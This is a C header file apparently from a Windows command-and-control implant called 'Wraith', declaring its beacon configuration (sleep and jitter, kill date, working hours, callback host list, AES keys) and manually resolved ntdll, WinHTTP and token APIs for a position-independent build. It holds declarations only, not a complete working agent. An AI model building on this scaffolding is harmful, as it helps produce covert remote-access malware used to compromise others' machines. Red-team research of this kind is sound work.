#ifndef WRAITH_H
#define WRAITH_H

#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <winhttp.h>
#include <iphlpapi.h>
#include <lm.h>

#include <common/Defines.h>
#include <common/Macros.h>
#include <common/Native.h>

#include <core/MiniStd.h>
#include <core/Win32.h>
#include <core/Parser.h>
#include <core/Package.h>
#include <core/Command.h>
#include <core/Transport.h>
#include <core/TransportHttp.h>

#include <crypt/AesCrypt.h>

#define WIN_FUNC(x) __typeof__(x) * x;

typedef struct _HOST_DATA
{
    LPWSTR  Host;
    DWORD   Port;
    BOOL    Dead;
    DWORD   Failures;
    struct  _HOST_DATA* Next;
} HOST_DATA, *PHOST_DATA;

typedef struct _INSTANCE
{
    PTEB    Teb;

    struct {
        PVOID  ModuleBase;
        DWORD  ModuleSize;
        DWORD  AgentID;
        BOOL   Connected;
        DWORD  PID;
        DWORD  TID;
        DWORD  PPID;
        DWORD  OS_Arch;
    } Session;

    struct {
        /* sleep delay */
        DWORD  Sleeping;
        DWORD  Jitter;

        struct {
            UINT64     KillDate;
            UINT32     WorkingHours;

            PHOST_DATA Host;    /* current host */
            PHOST_DATA Hosts;   /* host linked list */
            UINT32     NumHosts;
            DWORD      Secure;
            LPWSTR     UserAgent;
            LPWSTR*    Uris;
            LPWSTR*    Headers;

            struct {
                BOOL   Enabled;
                LPWSTR  Url;
            } Proxy;
        } Transport;

        /* communication AES keys */
        struct {
            PBYTE  Key;
            PBYTE  IV;
        } AES;

    } Config;

    HANDLE  hHttpSession;

    PPACKAGE MetaData;
    PPACKAGE Packages;
    UINT32    CurrentRequestID;

    struct {
        /* ntdll.dll — those are not in the mingw headers so they get
         * declared by hand instead of through WIN_FUNC */
        NTSTATUS ( *LdrLoadDll ) ( PCWSTR, ULONG, PUNICODE_STRING, PVOID * );
        NTSTATUS ( *LdrGetProcedureAddress ) ( PVOID, PANSI_STRING, ULONG, PVOID * );
        PVOID    ( *RtlAllocateHeap ) ( HANDLE, DWORD, SIZE_T );
        PVOID    ( *RtlFreeHeap ) ( HANDLE, DWORD, PVOID );
        ULONG    ( *RtlRandomEx ) ( PULONG );
        NTSTATUS ( *RtlGetVersion ) ( PVOID );
        VOID     ( *RtlExitUserThread ) ( DWORD );
        VOID     ( *RtlExitUserProcess ) ( DWORD );
        NTSTATUS ( *NtQueryInformationProcess ) ( HANDLE, INT, PVOID, DWORD, PDWORD );

        /* kernel32 */
        WIN_FUNC( LocalAlloc )
        WIN_FUNC( LocalReAlloc )
        WIN_FUNC( LocalFree )
        WIN_FUNC( GetComputerNameExA )
        WIN_FUNC( CreateThread )
        WIN_FUNC( CloseHandle )
        WIN_FUNC( WaitForSingleObjectEx )
        WIN_FUNC( GetLocalTime )
        WIN_FUNC( GetSystemTimeAsFileTime )

        /* advapi32 */
        WIN_FUNC( GetUserNameA )
        WIN_FUNC( OpenProcessToken )
        WIN_FUNC( GetTokenInformation )

        /* iphlpapi */
        WIN_FUNC( GetAdaptersInfo )

        /* winhttp */
        WIN_FUNC( WinHttpOpen )
        WIN_FUNC( WinHttpConnect )
        WIN_FUNC( WinHttpOpenRequest )
        WIN_FUNC( WinHttpSetOption )
        WIN_FUNC( WinHttpAddRequestHeaders )
        WIN_FUNC( WinHttpSendRequest )
        WIN_FUNC( WinHttpReceiveResponse )
        WIN_FUNC( WinHttpReadData )
        WIN_FUNC( WinHttpQueryHeaders )
        WIN_FUNC( WinHttpCloseHandle )
    } Win32;

    struct {
        PVOID  Ntdll;
        PVOID  Kernel32;
        PVOID  Advapi32;
        PVOID  Iphlpapi;
        PVOID  WinHttp;
    } Modules;

} INSTANCE, *PINSTANCE;

/* the instance pointer is reached through a getter on purpose. a plain
 * extern makes mingw route every access through a .refptr slot which
 * needs a base relocation at load time. that kills the flat pic build
 * where nothing applies relocations */
PINSTANCE WraithInstanceGet( VOID );

#define Instance ( WraithInstanceGet() )

/* core */
VOID WraithMain( PVOID ModuleInst, UINT64 DataOffset, UINT64 DataLength );
VOID WraithInit( PVOID ModuleInst );
VOID WraithMetaData( PPACKAGE* MetaData, BOOL Header );
VOID WraithRoutine( );
DWORD WraithIsElevated( VOID );

/* config */
VOID WraithConfig( );

/* runtime */
VOID WraithSleep( VOID );
BOOL InWorkingHours( VOID );
BOOL ReachedKillDate( VOID );

#endif
